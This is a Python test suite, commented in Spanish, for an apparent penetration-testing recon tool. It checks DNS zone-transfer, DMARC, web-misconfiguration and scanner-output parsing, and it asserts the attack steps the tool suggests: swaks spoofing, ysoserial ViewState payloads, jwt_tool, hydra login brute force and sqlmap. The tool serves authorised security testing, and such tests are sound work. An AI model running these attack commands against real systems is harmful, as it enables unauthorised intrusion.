    # #19: si el resolutor del sistema no da NS, se reintenta contra el DC escaneado (@ip).
    _real_have_d19, _real_rc_d19 = globals()["have"], run_capture
    def _fake_dns19(cmd, timeout=None, **kw):
        s = " ".join(cmd)
        if "NS" in cmd and "@1.2.3.4" in s:
            return 0, "ns1.corp.local.\n"
        if "NS" in cmd:   # resolutor del sistema: vacío
            return 0, ""
        if "axfr" in cmd:
            return 0, ";; Transfer failed."
        return 0, ""
    globals()["have"], globals()["run_capture"] = (lambda *_a, **_k: True), _fake_dns19
    try:
        _dns19 = fp_dns_nameservers(["corp.local"], None, dc_ip="1.2.3.4")
    finally:
        globals()["have"], globals()["run_capture"] = _real_have_d19, _real_rc_d19
    assert any("corp.local" in s["cmd"] and "@1.2.3.4" in s["cmd"] for s in _dns19["steps"]), _dns19["steps"]
    assert any("ns1.corp.local" in t for _s, t in _dns19["findings"]), _dns19["findings"]
    # 2.10.0 W10 DMARC: _fake_dns19 devuelve "" para _dmarc.corp.local → dominio SPOOFEABLE (media)
    assert any(c["cmd"] == "dig _dmarc.corp.local TXT +short" for c in _dns19["steps"]), _dns19["steps"]
    assert any(sev == "media" and "DMARC ausente" in t and "SPOOFEABLE" in t
               for sev, t in _dns19["findings"]), _dns19["findings"]
    # …y el caso spoofeable deja un paso CONCRETO (swaks con el dominio real), no uno genérico
    assert any("swaks" in n and "corp.local" in n for n in _dns19["next"]), _dns19["next"]
    # …y con p=reject NO sale hallazgo de spoofing (política estricta → _dmarc_verdict devuelve None)
    def _fake_dns_dmarc_strict(cmd, timeout=None, **kw):
        if "_dmarc.corp.local" in cmd:
            return 0, '"v=DMARC1; p=reject; rua=mailto:dmarc@corp.local"\n'
        if "NS" in cmd:
            return 0, "ns1.corp.local.\n"
        return 0, ""
    globals()["have"], globals()["run_capture"] = (lambda *_a, **_k: True), _fake_dns_dmarc_strict
    try:
        _dnsdm = fp_dns_nameservers(["corp.local"], None, dc_ip="1.2.3.4")
    finally:
        globals()["have"], globals()["run_capture"] = _real_have_d19, _real_rc_d19
    assert not any("DMARC" in t and ("ausente" in t or "spoofeable" in t.lower())
                   for _s, t in _dnsdm["findings"]), _dnsdm["findings"]

    # BUG real reportado en vivo (DC01/soupedecode.local): fp_dns debe colapsar discover_domains()
    # a la zona APEX (base_domain) antes de usarla como target de AXFR+brute-de-subzonas — si
    # domains solo trae el HOSTNAME del DC ("dc01.soupedecode.local", lo normal: lo saca de un
    # banner SMB/Kerberos/cert, nunca el apex "pelado"), antes se probaba el AXFR/brute contra
    # 'dc01.soupedecode.local' como si FUERA una zona propia (ns.dc01.…, admin.dc01.…: 20+
    # consultas SOA sin sentido) y la zona real 'soupedecode.local' nunca se llegaba a probar
    # por este camino.
    _dns_cmds_bug = []
    def _fake_dns_apex_bug(cmd, timeout=None, **kw):
        _dns_cmds_bug.append(" ".join(cmd))
        return 0, ""
    _real_have_dbug, _real_rc_dbug = globals()["have"], run_capture
    globals()["have"], globals()["run_capture"] = (lambda *_a, **_k: True), _fake_dns_apex_bug
    try:
        fp_dns("10.0.0.1", [{"port": 53, "name": "domain", "scripts": {}}], [], {},
               ["dc01.soupedecode.local"], None, False)
    finally:
        globals()["have"], globals()["run_capture"] = _real_have_dbug, _real_rc_dbug
    assert "dig any soupedecode.local @10.0.0.1 +noall +answer" in _dns_cmds_bug, _dns_cmds_bug   # la zona APEX, no el hostname
    assert "dig axfr soupedecode.local @10.0.0.1" in _dns_cmds_bug, _dns_cmds_bug
    assert "dig any dc01.soupedecode.local @10.0.0.1 +noall +answer" not in _dns_cmds_bug         # NUNCA el hostname como "la zona"
    assert "dig axfr dc01.soupedecode.local @10.0.0.1" not in _dns_cmds_bug                       # NUNCA AXFR del hostname como si fuera apex
    # el hostname SÍ puede aparecer como candidato de SUBZONA legítimo (¿es él mismo un punto de
    # delegación?), pero SIEMPRE colgando de la zona apex correcta — nunca como base de más
    # subdominios inventados tipo 'ns.dc01.soupedecode.local'/'admin.dc01.soupedecode.local'.
    assert not any(".dc01.soupedecode.local" in c for c in _dns_cmds_bug), _dns_cmds_bug
    # con VARIOS hostnames bajo la MISMA zona (el caso típico: DC + otro equipo), colapsa a UNA
    # sola zona apex — no repite el AXFR dos veces contra el mismo dominio.
    _dns_cmds_bug2 = []
    def _fake_dns_apex_bug2(cmd, timeout=None, **kw):
        _dns_cmds_bug2.append(" ".join(cmd))
        return 0, ""
    globals()["have"], globals()["run_capture"] = (lambda *_a, **_k: True), _fake_dns_apex_bug2
    try:
        fp_dns("10.0.0.1", [{"port": 53, "name": "domain", "scripts": {}}], [], {},
               ["dc01.soupedecode.local", "file01.soupedecode.local"], None, False)
    finally:
        globals()["have"], globals()["run_capture"] = _real_have_dbug, _real_rc_dbug
    assert sum(1 for c in _dns_cmds_bug2 if c == "dig axfr soupedecode.local @10.0.0.1") == 1, _dns_cmds_bug2
    # PTR reverso: parser puro
    assert _parse_ptr_names("trick.htb.\n") == ["trick.htb"]
    assert _parse_ptr_names("dc01.trick.htb.\ntrick.htb.\n") == ["dc01.trick.htb", "trick.htb"]
    assert _parse_ptr_names(";; connection timed out; no servers could be reached") == []
    assert _parse_ptr_names("180.227.129.10.in-addr.arpa.") == []   # el nombre inverso ecoado NO cuenta
    assert _parse_ptr_names("") == []
    # PTR reverso destraba el AXFR en vivo (HTB Trick): SIN -D ni domains, el PTR devuelve el
    # dominio y con eso el AXFR del apex se dispara SOLO; el hostname se propaga por
    # active_subdomains para /etc/hosts + vhost.
    _dns_ptr_cmds = []
    def _fake_dns_ptr(cmd, timeout=None, **kw):
        _dns_ptr_cmds.append(" ".join(cmd))
        if cmd[:2] == ["dig", "-x"]:
            return 0, "trick.htb.\n"
        if cmd[:2] == ["dig", "axfr"] and "trick.htb" in cmd:   # el apex SÍ transfiere (como Trick)
            return 0, ("trick.htb. 604800 IN SOA trick.htb. root.trick.htb. 2 604800 86400 2419200 604800\n"
                       "trick.htb. 604800 IN NS trick.htb.\n"
                       "preprod-payroll.trick.htb. 604800 IN CNAME trick.htb.\n")
        return 0, ""
    globals()["have"], globals()["run_capture"] = (lambda *_a, **_k: True), _fake_dns_ptr
    try:
        _ptr_res = fp_dns("10.129.227.180", [{"port": 53, "name": "domain", "scripts": {}}],
                          [], {}, [], None, False)
    finally:
        globals()["have"], globals()["run_capture"] = _real_have_dbug, _real_rc_dbug
    assert "dig -x 10.129.227.180 @10.129.227.180 +short" in _dns_ptr_cmds, _dns_ptr_cmds
    assert "dig axfr trick.htb @10.129.227.180" in _dns_ptr_cmds, _dns_ptr_cmds   # PTR → AXFR del apex descubierto
    assert any("PTR reverso" in t for _s, t in _ptr_res["findings"]), _ptr_res["findings"]
    # end-to-end (reproduce HTB Trick): PTR descubre trick.htb → AXFR transfiere → el vhost
    # preprod-payroll.trick.htb del volcado se propaga por active_subdomains para /etc/hosts+vhost
    _ptr_subs = _ptr_res.get("active_subdomains", [])
    assert "trick.htb" in _ptr_subs and "preprod-payroll.trick.htb" in _ptr_subs, _ptr_subs
    assert any("AXFR permitido en trick.htb" in t for _s, t in _ptr_res["findings"]), _ptr_res["findings"]
    assert any("Hostnames en el volcado AXFR" in t for _s, t in _ptr_res["findings"]), _ptr_res["findings"]
    # Windows → wordlists -lowercase (URLs case-insensitive); Linux → se quedan igual
    assert _target_is_windows([{"port": 3389, "name": "ms-wbt-server", "scripts": {}}], {}) is True   # RDP
    assert _target_is_windows([{"port": 80, "name": "http", "product": "Apache httpd 2.4.53", "extrainfo": "Win64", "scripts": {}}], {}) is True
    assert _target_is_windows([], {"smb-os-discovery": "OS: Windows Server 2019 Standard"}) is True
    assert _target_is_windows([{"port": 80, "name": "http", "product": "Apache", "extrainfo": "Ubuntu", "scripts": {}}], {}) is False
    _wl_dir = Path(tempfile.mkdtemp())
    (_wl_dir / "d.txt").write_text("x", encoding="utf-8")
    (_wl_dir / "d-lowercase.txt").write_text("x", encoding="utf-8")
    (_wl_dir / "big.txt").write_text("x", encoding="utf-8")   # sin variante -lowercase
    assert _lowercase_wordlists([str(_wl_dir / "d.txt"), str(_wl_dir / "big.txt")]) == \
        [str(_wl_dir / "d-lowercase.txt"), str(_wl_dir / "big.txt")]
    assert _wafw00f_waf("[+] The site https://x is behind Wordfence (Defiant) WAF.") == "Wordfence (Defiant)"
    assert _wafw00f_waf("[+] No WAF detected by the generic detection") is None
    assert {p for p, *_ in WEB_WELL_KNOWN} == {".well-known/security.txt", ".well-known/openid-configuration"}
    assert _robots_paths("User-agent: *\nAllow: /index.html\nDisallow: /admin_h1dd3n\n") == \
        ["/index.html", "/admin_h1dd3n"]
    assert _robots_paths("Disallow: /x\ndisallow: /x\nDISALLOW: /y") == ["/x", "/y"]  # dedup, case-insensitive
    assert _robots_paths("") == [] and _robots_paths("User-agent: *\n") == []
    # #0: Sitemap de robots.txt (URLs reales del sitio), deduplicado y en orden.
    assert _robots_sitemaps("Sitemap: https://x/sitemap.xml\nDisallow: /a\nSitemap: https://x/s2.xml\nSitemap: https://x/sitemap.xml") \
        == ["https://x/sitemap.xml", "https://x/s2.xml"]
    assert _robots_sitemaps("User-agent: *\nDisallow: /x") == []
    assert _parse_ports("80, 443,80,abc,99999") == [80, 443]                # dedup + descarta inválidos
    # Rangos estilo nmap (memoria muscular): se expanden; mezcla con puertos sueltos; rango inválido se descarta.
    assert _parse_ports("8000-8003") == [8000, 8001, 8002, 8003]
    assert _parse_ports("80,443,8000-8002") == [80, 443, 8000, 8001, 8002]
    assert _parse_ports("22,20-22") == [20, 21, 22]                          # solapamiento → dedup
    assert _parse_ports("8100-8000") == [] and _parse_ports("0-5") == [] and _parse_ports("80-99999") == []  # A>B / fuera de rango
    assert _parse_ports("a-b") == [] and _parse_ports("8000-") == []         # rango mal formado → descartado, no peta
    assert _parse_hostnames(" App.X.local, dev.x.local ,,App.x.local") == ["app.x.local", "dev.x.local"]
    # BUG real reportado en vivo ("porque no ha tirado nikto???"): nikto 2.6.1 real dice
    # 'N items reported on THE remote host' (plural llano, sin paréntesis, CON 'the') — el
    # formato VIEJO ('item(s)'/sin 'the') y el NUEVO deben casar los dos.
    assert _parse_nikto_items("+ 1316 requests: 0 error(s) and 12 item(s) reported on remote host") == 12   # formato viejo
    assert _parse_nikto_items("+ 8001 requests: 0 errors and 17 items reported on the remote host") == 17  # formato real de nikto 2.6.1 (operador)
    assert _parse_nikto_items("+ 1 requests: 0 error and 1 item reported on the remote host") == 1          # singular, por si acaso
    assert _parse_nikto_items("") == 0 and _parse_nikto_items("sin línea resumen") == 0
    # TRACE/XST: señal NUEVA que ningún otro check de palantir cubre (a diferencia de
    # /server-status, /icons/ o cabeceras, que palantir ya comprueba por su cuenta).
    assert _nikto_trace_xst(
        "+ [000434] /: HTTP TRACE method is active and replies which suggests the host is "
        "vulnerable to XST. See: https://owasp.org/www-community/attacks/Cross_Site_Tracing") is True
    assert _nikto_trace_xst("+ No CGI Directories found") is False
    assert _nikto_trace_xst("") is False

    # 2.10.0 W1-W7 en fp_web_fast (todo SOLO LECTURA; _http_get mockeado con respuestas canónicas).
    # have()=False salta whatweb/wafw00f/creds/IIS y deja el camino directo a los chequeos _http_get.
    _real_have_wf, _real_rc_wf = globals()["have"], run_capture
    _real_hget_wf, _real_nse_wf = globals()["_http_get"], globals()["_nse_for"]

    def _fake_hget_web(u, timeout=8, method="GET", host=None, follow=True, max_bytes=65536, extra_headers=None):
        if method == "OPTIONS":
            return 200, {"allow": "GET, POST, OPTIONS"}, ""
        if u.endswith("/.svn/wc.db"):                    # W2: working copy SVN expuesto
            return 200, {}, "SQLite format 3\x00rest-of-header"
        if u.endswith("/openapi.json"):                  # W1: spec OpenAPI
            return 200, {}, '{"openapi":"3.0.0","paths":{"/pets":{"get":{}}}}'
        if u.endswith("/favicon.ico"):                   # W4: favicon
            return 200, {}, "ICONDATA-FOO-123"
        if u.endswith("/graphql"):                       # W6: GraphQL (400 "Must provide query")
            return 400, {}, '{"errors":[{"message":"Must provide query string."}]}'
        if u.endswith("/"):                              # raíz
            if extra_headers and "Origin" in extra_headers:   # W3: CORS refleja Origin + creds
                return (200, {"access-control-allow-origin": extra_headers["Origin"],
                              "access-control-allow-credentials": "true"}, "")
            # GET raíz normal: cuerpo con JWT alg:none (W7), __VIEWSTATE ASP.NET (W7b) y cabeceras pobres
            return (200, {"server": "nginx", "set-cookie": "s=1"},
                    '<html>t=eyJhbGciOiJub25lIn0.eyJ1IjoiYSJ9. '
                    '<input type="hidden" name="__VIEWSTATE" value="/wEPDwUK..." />'
                    '<input type="hidden" name="__VIEWSTATEGENERATOR" value="CA0B0334" /></html>')
        return 404, {}, ""

    globals()["have"], globals()["run_capture"], globals()["_http_get"], globals()["_nse_for"] = (
        (lambda *_a, **_k: False), (lambda *a, **k: (1, "")), _fake_hget_web, (lambda *a, **k: []))
    try:
        _wfres, _wfww = fp_web_fast("10.0.0.1", {"port": 80, "name": "http", "tunnel": "",
                                     "product": "", "version": "", "extrainfo": "", "scripts": {}}, [], {}, False)
    finally:
        globals()["have"], globals()["run_capture"], globals()["_http_get"], globals()["_nse_for"] = (
            _real_have_wf, _real_rc_wf, _real_hget_wf, _real_nse_wf)
    _wft = [t for _s, t in _wfres["findings"]]
    assert any(_s == "alta" and ".svn/ expuesto" in t for _s, t in _wfres["findings"]), _wft   # W2
    assert any("API doc expuesta" in t and "openapi.json" in t for t in _wft), _wft            # W1
    assert any(_s == "alta" and "CORS" in t for _s, t in _wfres["findings"]), _wft             # W3 (reflejo+creds)
    assert any("favicon hash" in t for t in _wft), _wft                                        # W4
    assert any("shodan search http.favicon.hash" in n for n in _wfres["next"]), _wfres["next"]  # W4 pivot
    assert any("GraphQL" in t for t in _wft), _wft                                             # W6
    # W6: introspección PROFUNDA (queryType/mutationType + fields) y graphql-cop (funciona sin introspección)
    _gq_key = next(t for t in _wft if "GraphQL" in t)
    _gq_cmds = _wfres.get("_cmd_for", {}).get(_gq_key, [])
    assert any("queryType" in c and "mutationType" in c and "fields" in c for c in _gq_cmds), _gq_cmds
    assert any("graphql-cop" in c for c in _gq_cmds), _gq_cmds
    assert any(_s == "alta" and "alg:none" in t for _s, t in _wfres["findings"]), _wft         # W7
    # W7b: __VIEWSTATE presente → deserialización ASP.NET + badsecrets (read-only) + ysoserial con generator.
    _vs_key = next((t for _s, t in _wfres["findings"] if "__VIEWSTATE" in t), None)
    assert _vs_key and "deserialización" in _vs_key, _wft
    _vs_cmds = _wfres.get("_cmd_for", {}).get(_vs_key, [])
    assert any("badsecrets" in c for c in _vs_cmds), _vs_cmds
    assert any("ysoserial" in c and "--generator=CA0B0334" in c for c in _vs_cmds), _vs_cmds   # generator capturado del HTML
    # Cada hallazgo alta nuevo lleva su comando CONCRETO vinculado (_cmd_for) → en quick_wins sale
    # 'targeted', no "los primeros N del pool". (.svn ya lo hace; aquí CORS, JWT y la API doc.)
    _wf_cmdfor = _wfres.get("_cmd_for", {})
    _cors_key = next(t for _s, t in _wfres["findings"] if "CORS" in t)
    assert any("access-control" in c for c in _wf_cmdfor.get(_cors_key, [])), _wf_cmdfor        # W3
    _jwt_key = next(t for _s, t in _wfres["findings"] if "alg:none" in t)
    assert any("jwt_tool" in c and "-X a" in c for c in _wf_cmdfor.get(_jwt_key, [])), _wf_cmdfor  # W7
    _svn_key = next(t for _s, t in _wfres["findings"] if ".svn/ expuesto" in t)
    assert any("svn-extractor" in c for c in _wf_cmdfor.get(_svn_key, [])), _wf_cmdfor          # W2

    # Integración de punta a punta con la salida REAL capturada en vivo (nikto v2.6.1 contra
    # DC04/soupedecode.local) — confirma que, con el bug SIN arreglar, esto no producía NINGÚN
    # hallazgo de nikto (el caso real que motivó el fix), y que arreglado SÍ los produce.
    _real_nikto_out = (
        "- Nikto v2.6.1\n"
        "+ Target IP:          192.168.1.208\n"
        "+ Server: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12\n"
        "+ [000434] /: HTTP TRACE method is active and replies which suggests the host is "
        "vulnerable to XST. See: https://owasp.org/www-community/attacks/Cross_Site_Tracing\n"
        "+ [013587] /: Suggested security header missing: content-security-policy.\n"
        "+ 8001 requests: 0 errors and 17 items reported on the remote host\n"
        "+ End Time:           2026-11-24 22:52:05 (GMT1) (55 seconds)\n"
    )
    _real_have_nk, _real_rc_nk, _real_nikto_g = globals()["have"], run_capture, globals()["NIKTO"]
    globals()["have"] = lambda name: name == "nikto"
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (0, _real_nikto_out)
    globals()["NIKTO"] = True
    try:
        _nres = _fp("web", "Web http://:80", [80])
        fp_web_slow("192.168.1.208", {"port": 80, "name": "http", "tunnel": ""}, _nres, "", {}, False)
    finally:
        globals()["have"], globals()["run_capture"], globals()["NIKTO"] = _real_have_nk, _real_rc_nk, _real_nikto_g
    assert any(s == "media" and "Nikto 80: 17 ítem(s) reportados" in t for s, t in _nres["findings"]), _nres["findings"]
    assert any(s == "alta" and "HTTP TRACE" in t and "XST" in t for s, t in _nres["findings"]), _nres["findings"]
    assert any("curl -X TRACE" in n for n in _nres["next"]), _nres["next"]

    # Troceo de fp_web_slow (refactor interno, sin cambio de comportamiento): las 4 fases
    # opt-in (--nikto/--nuclei/--cms-scan/--crawl) ahora son helpers aparte
    # (_fp_web_nikto/_fp_web_nuclei/_fp_web_cms/_fp_web_crawl). Integración con las 4 ACTIVAS
    # A LA VEZ, confirmando que fp_web_slow las encadena todas igual que antes del split.
    _real_have_4, _real_rc_4, _real_hget_4 = globals()["have"], run_capture, globals()["_http_get"]
    _real_n4, _real_c4, _real_cms4 = globals()["NUCLEI"], globals()["CRAWL"], globals()["CMS_SCAN"]
    _nuclei_jsonl4 = json.dumps({"template-id": "CVE-2021-9999",
                                 "info": {"name": "RCE demo", "severity": "critical"}, "matched-at": "http://x/"})
    _wp_json4 = json.dumps({
        "version": {"number": "6.4.2", "vulnerabilities": [{"title": "X"}]},
        "plugins": {}, "themes": {}, "users": {"admin": {}},
    })
    _katana_jsonl4 = json.dumps({"request": {"endpoint": "http://192.168.1.208/"}, "response": {"status_code": 200}})

    def _fake_run_capture4(cmd, timeout=None, **kw):
        exe = cmd[0]
        if exe == "nikto":
            return 0, _real_nikto_out
        if exe == "nuclei":
            return 0, _nuclei_jsonl4
        if exe == "wpscan":
            return 0, _wp_json4
        if exe == "katana":
            return 0, _katana_jsonl4
        return 1, ""

    globals()["have"] = lambda name: name in ("nikto", "nuclei", "wpscan", "katana")
    globals()["run_capture"] = _fake_run_capture4
    globals()["_http_get"] = lambda u, timeout=8, method="GET", **kw: (200, {"allow": "GET, POST"}, "")
    globals()["NIKTO"], globals()["NUCLEI"], globals()["CRAWL"], globals()["CMS_SCAN"] = True, True, True, True
    try:
        _nres4 = _fp("web", "Web http://:80", [80])
        fp_web_slow("192.168.1.208", {"port": 80, "name": "http", "tunnel": ""}, _nres4,
                    "HTTPServer[Apache], WordPress[6.4.2], PHP[8.1]", {}, False)
    finally:
        globals()["have"], globals()["run_capture"], globals()["_http_get"] = _real_have_4, _real_rc_4, _real_hget_4
        globals()["NUCLEI"], globals()["CRAWL"], globals()["CMS_SCAN"] = _real_n4, _real_c4, _real_cms4
        globals()["NIKTO"] = _real_nikto_g
    _t4 = [t for _s, t in _nres4["findings"]]
    assert any("Nikto 80" in t for t in _t4), _t4                            # _fp_web_nikto
    assert any("Nuclei 80" in t and "CVE-2021-9999" in t for t in _t4), _t4   # _fp_web_nuclei
    assert any("WPScan 80" in t for t in _t4), _t4                           # _fp_web_cms
    assert any("Katana 80" in t for t in _t4), _t4                           # _fp_web_crawl

    # --cms-scan: detección de CMS (puro) + parseo de wpscan -f json (tolerante a JSON roto)
    assert _detect_cms("HTTPServer[Apache], WordPress[6.4.2], PHP[8.1]") == "wordpress"
    assert _detect_cms("MetaGenerator[Joomla! - Open Source CMS]") == "joomla"
    assert _detect_cms("http://x [200 OK] Apache[2.4], Title[Migrating from WordPress to Hugo]") is None
    assert _detect_cms("http://wordpress.box.htb/ [301 Moved] RedirectLocation[http://joomla.x/]") is None
    assert _detect_cms("Title[Blog], WordPress, PHP[8.1]") == "wordpress"          # plugin sin versión (nombre pelado)
    assert _detect_cms("Apache, PHP") is None
    # _whatweb_products: solo tokens con firma propia ('Nombre[valor]'), sin el ruido
    # de fingerprinting (jQuery/cookies/IP...) ni duplicados, orden de aparición.
    _ww = ("Country[RESERVED][ZZ], IP[10.129.202.136], HTTPServer[Apache/2.4.41], "
           "Apache[2.4.41], JQuery[3.5.1], PHP[7.4.3], Title[Welcome], Jenkins[2.303], "
           "Cookies[JSESSIONID], X-Powered-By[PHP/7.4.3], Apache[2.4.41]")
    assert _whatweb_products(_ww) == ["Apache", "PHP", "Jenkins"]   # HTTPServer fuera: repite Apache sin aportar nada
    assert _whatweb_products("WordPress[6.4.2], Apache[2.4.41]", exclude={"wordpress"}) == ["Apache"]
    assert _whatweb_products("sin tokens con corchetes aquí") == []
    # _CREDS_SEARCH_IGNORE: Apache/PHP/nginx... nunca son "el panel de login" -> fuera de la búsqueda de creds
    assert _whatweb_products(_ww, exclude=_CREDS_SEARCH_IGNORE) == ["Jenkins"]
    # creds search: parser puro de la tabla ASCII (formato real confirmado en vivo)
    _creds_tbl = ("+---------+----------+----------+\n"
                  "| Product | username | password |\n"
                  "+---------+----------+----------+\n"
                  "| tomcat  |  admin   |  admin   |\n"
                  "| tomcat  |  admin   | <blank>  |\n"
                  "+---------+----------+----------+")
    assert _parse_creds_search(_creds_tbl) == [("tomcat", "admin", "admin"), ("tomcat", "admin", "")]
    assert _parse_creds_search("[-] Product not found in database 🦕") == []
    assert _parse_creds_search("") == []
    assert _wpscan_summary("not json") is None
    _wp_json = json.dumps({
        "version": {"number": "6.4.2", "vulnerabilities": [{"title": "X"}]},
        "plugins": {"akismet": {"vulnerabilities": [{"title": "Y"}, {"title": "Z"}]}},
        "themes": {"twentytwenty": {"vulnerabilities": []}},
        "users": {"admin": {}, "editor": {}},
    })
    _wps = _wpscan_summary(_wp_json)
    assert _wps["total_vulns"] == 3 and _wps["users"] == ["admin", "editor"]
    assert ("core 6.4.2", 1) in _wps["components"] and ("akismet", 2) in _wps["components"]
    # wpscan: avisos de Ruby (stderr mezclado) alrededor del JSON no lo invalidan; scan_aborted y
    # vuln_api.error (sin --api-token) se exponen en vez de parecer "0 vulnerabilidades"
    _wps_noise = _wpscan_summary("warning: Ruby 3.0\n" + _wp_json + "\n[!] algo en stderr")
    assert _wps_noise and _wps_noise["total_vulns"] == 3 and _wps_noise["aborted"] == ""
    _wps_ab = _wpscan_summary(json.dumps({"scan_aborted": "The URL supplied redirects to http://box.htb/"}))
    assert _wps_ab["aborted"].startswith("The URL supplied redirects") and _wps_ab["total_vulns"] == 0
    _wps_nt = _wpscan_summary(json.dumps({"vuln_api": {"error": "No WPScan API Token given"}, "plugins": {"a": {}}}))
    assert "API Token" in _wps_nt["vuln_api_error"]
    _wps_nt_f = _nres_wp = _fp("web", "Web", [80])
    _real_have_wp, _real_rc_wp, _real_cms_wp = globals()["have"], run_capture, globals()["CMS_SCAN"]
    globals()["have"] = lambda name: name == "wpscan"
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (0, json.dumps({"scan_aborted": "redirects to http://box.htb/"}))
    globals()["CMS_SCAN"] = True
    try:
        _fp_web_cms(_nres_wp, "http://10.0.0.1:80/", 80, "WordPress[6.4]")
    finally:
        globals()["have"], globals()["run_capture"], globals()["CMS_SCAN"] = _real_have_wp, _real_rc_wp, _real_cms_wp
    assert any("WPScan 80: ABORTADO" in t for _s, t in _wps_nt_f["findings"]), _wps_nt_f["findings"]
    # joomscan: la cabecera '[+] Core Joomla Vulnerability' sale SIEMPRE; solo cuentan CVE/EDB reales
    # (OWASP/joomscan exploit/verexploit.pl: dprint + fprint 'Target Joomla core is not vulnerable')
    _js_clean = ("[+] Core Joomla Vulnerability\n[++] Target Joomla core is not vulnerable\n"
                 "[+] Checking Directory Listing\n[++] directory has directory listing :\n")
    assert _joomscan_refs(_js_clean) == 0
    _js_vuln = ("[+] Core Joomla Vulnerability\n[++] Joomla! 1.0.9 - (Weblinks) Blind SQL Injection\n"
                "CVE : CVE-2006-7247\nEDB : https://www.exploit-db.com/exploits/1922/\n")
    assert _joomscan_refs(_js_vuln) == 2
    # droopescan: formato real de sus plantillas enumerate_*.mustache (sin CVEs ni la palabra 'vulnerab')
    _ds_out = ("[+] Plugins found:\n    profile http://x/modules/profile/\n        http://x/modules/profile/LICENSE.txt\n"
               "    php http://x/modules/php/\n\n[+] No themes found.\n\n"
               "[+] Possible version(s):\n    7.56\n    7.57\n\n"
               "[+] Possible interesting urls found:\n    Default admin - http://x/user/login\n")
    _ds = _droopescan_summary(_ds_out)
    assert _ds == {"versions": ["7.56", "7.57"], "modules": 2, "urls": 1}, _ds
    assert _droopescan_summary("[+] No plugins found.\n[+] No interesting urls found.\n") == \
        {"versions": [], "modules": 0, "urls": 0}
    # emails: nombres de recurso con '@' (logo@2x.png, jquery@3.6.0.min.js) no son correos
    _em, _ = _extract_emails_comments('<img src="logo@2x.png"><script src="jquery@3.6.0.min.js"></script> admin@box.htb')
    assert _em == ["admin@box.htb"], _em
    # IDOR secuencial: el comando sugerido sustituye el valor por "$i" (antes iteraba sobre una URL fija)
    _idu = _idor_seq_url({"url": "http://x/api/user?id=42&v=1", "param": "id", "value": "42"})
    assert _idu == "'http://x/api/user?id='\"$i\"'&v=1'", _idu
    # whatweb → CVE de versión NO depende del crawl: fp_web_slow lo hace sin --crawl
    _nres_bc = _fp("web", "Web", [80])
    _real_have_bc = globals()["have"]
    globals()["have"] = lambda name: False
    try:
        fp_web_slow("10.0.0.1", {"port": 80, "name": "http", "tunnel": ""}, _nres_bc, "ProFTPD 1.3.5", {}, False)
    finally:
        globals()["have"] = _real_have_bc
    assert any("CVE-2015-3306" in t for _s, t in _nres_bc["findings"]), _nres_bc["findings"]
    # Fase 7b: el Ctrl-C de la Fase 6 deja _FUZZ_STOP puesto; run_one lo limpia antes de la 7b
    import inspect as _insp
    _ro_src = _insp.getsource(run_one)
    assert _ro_src.index("_FUZZ_STOP.clear()", _ro_src.index("vh_fqdns = sorted")) < _ro_src.index('phase(f"Fase 7b')
    # --crawl: parseo del jsonl de katana (esquema real: URL en request.endpoint,
    # formularios en response.forms — verificado en vivo contra inlanefreight.com)
    _katana_jsonl = "\n".join([
        json.dumps({"request": {"endpoint": "http://x.com/"}, "response": {"status_code": 200}}),
        "not json, línea rota",
        json.dumps({"request": {"endpoint": "http://x.com/app.js", "tag": "script"}, "response": {"status_code": 200}}),
        json.dumps({"request": {"endpoint": "http://x.com/login"},
                    "response": {"status_code": 200, "forms": [{"method": "POST", "action": "/login"}]}}),
    ])
    _kr = _parse_katana_jsonl(_katana_jsonl)
    assert _kr["urls"] == ["http://x.com/", "http://x.com/app.js", "http://x.com/login"]
    assert _kr["forms"] == ["http://x.com/login"]
    assert _parse_katana_jsonl("")["urls"] == []
    # --crawl → wordlists A MEDIDA (CeWL/Username Anarchy/CUPP → hydra): el helper siempre propone
    # las tres herramientas y, si katana vio un formulario, añade el hydra contra ESE login (host,
    # puerto y ruta sacados de la URL del formulario; -S si era https).
    _wr = _wordlist_recos("http://x.com/", ["https://x.com:8443/login"], {"a@b.com"})
    assert any(r.startswith("cewl ") and r.split("   #", 1)[0].rstrip().endswith("http://x.com/")
               for r in _wr)  # url al final del comando (canónico: cewl [opciones] url)
    assert any("username-anarchy" in r for r in _wr) and any(r.startswith("cupp -i") for r in _wr)
    _hy = [r for r in _wr if r.startswith("hydra ")][0]
    assert "x.com -s 8443 -S http-post-form" in _hy and '"/login:username=^USER^' in _hy
    assert "a@b.com" in [r for r in _wr if "username-anarchy" in r][0]   # usa el email crawleado
    # sin formularios ni emails: tres recomendaciones, ninguna de hydra, hint genérico de usuario
    _wr0 = _wordlist_recos("http://x.com/")
    assert len(_wr0) == 3 and not any(r.startswith("hydra ") for r in _wr0)
    assert "cuando no conoces el formato de cuenta" in [r for r in _wr0 if "username-anarchy" in r][0]
    # puerto malformado en la URL del formulario: NO debe lanzar; cae al puerto por defecto (80/http)
    _wrp = _wordlist_recos("http://x.com/", ["http://x.com:99999/bad"])
    _hyp = [r for r in _wrp if r.startswith("hydra ")][0]
    assert "x.com -s 80 http-post-form" in _hyp and "-S" not in _hyp
    # --crawl → SQL injection (sqlmap SOLO recomendado, NUNCA ejecutado): el parser saca también
    # 'params' (URLs con ?x= sobre recurso NO estático) y 'form_details' (method/action/campos).
    _kjson_sqli = "\n".join([
        json.dumps({"request": {"endpoint": "http://x.com/product.php?id=5"}, "response": {"status_code": 200}}),
        json.dumps({"request": {"endpoint": "http://x.com/style.css?v=9"}, "response": {"status_code": 200}}),
        json.dumps({"request": {"endpoint": "http://x.com/app.js?cache=1"}, "response": {"status_code": 200}}),
        json.dumps({"request": {"endpoint": "http://x.com/login"},
                    "response": {"status_code": 200, "forms": [{"method": "POST", "action": "/login",
                                 "parameters": ["username", "password", "csrf_token"]}]}}),
    ])
    _ksq = _parse_katana_jsonl(_kjson_sqli)
    assert _ksq["params"] == ["http://x.com/product.php?id=5"]   # .css?v=/.js?cache= estáticos se filtran
    assert _ksq["form_details"][0]["action"] == "http://x.com/login"   # action relativa resuelta contra la página
    assert _ksq["form_details"][0]["parameters"] == ["username", "password", "csrf_token"]
    _sq = _sqli_recos(_ksq["params"], _ksq["form_details"], _ksq["forms"], base_url="http://x.com/")
    # 0) auto-descubrimiento SIEMPRE primero (lo pidió el operador): la 1ª reco deja que sqlmap
    #    recorra el sitio (--crawl --forms), no solo lo que katana ya parseó
    assert _sq[0].startswith('sqlmap -u http://x.com/ ') and "--crawl=2 --forms" in _sq[0], _sq[0]
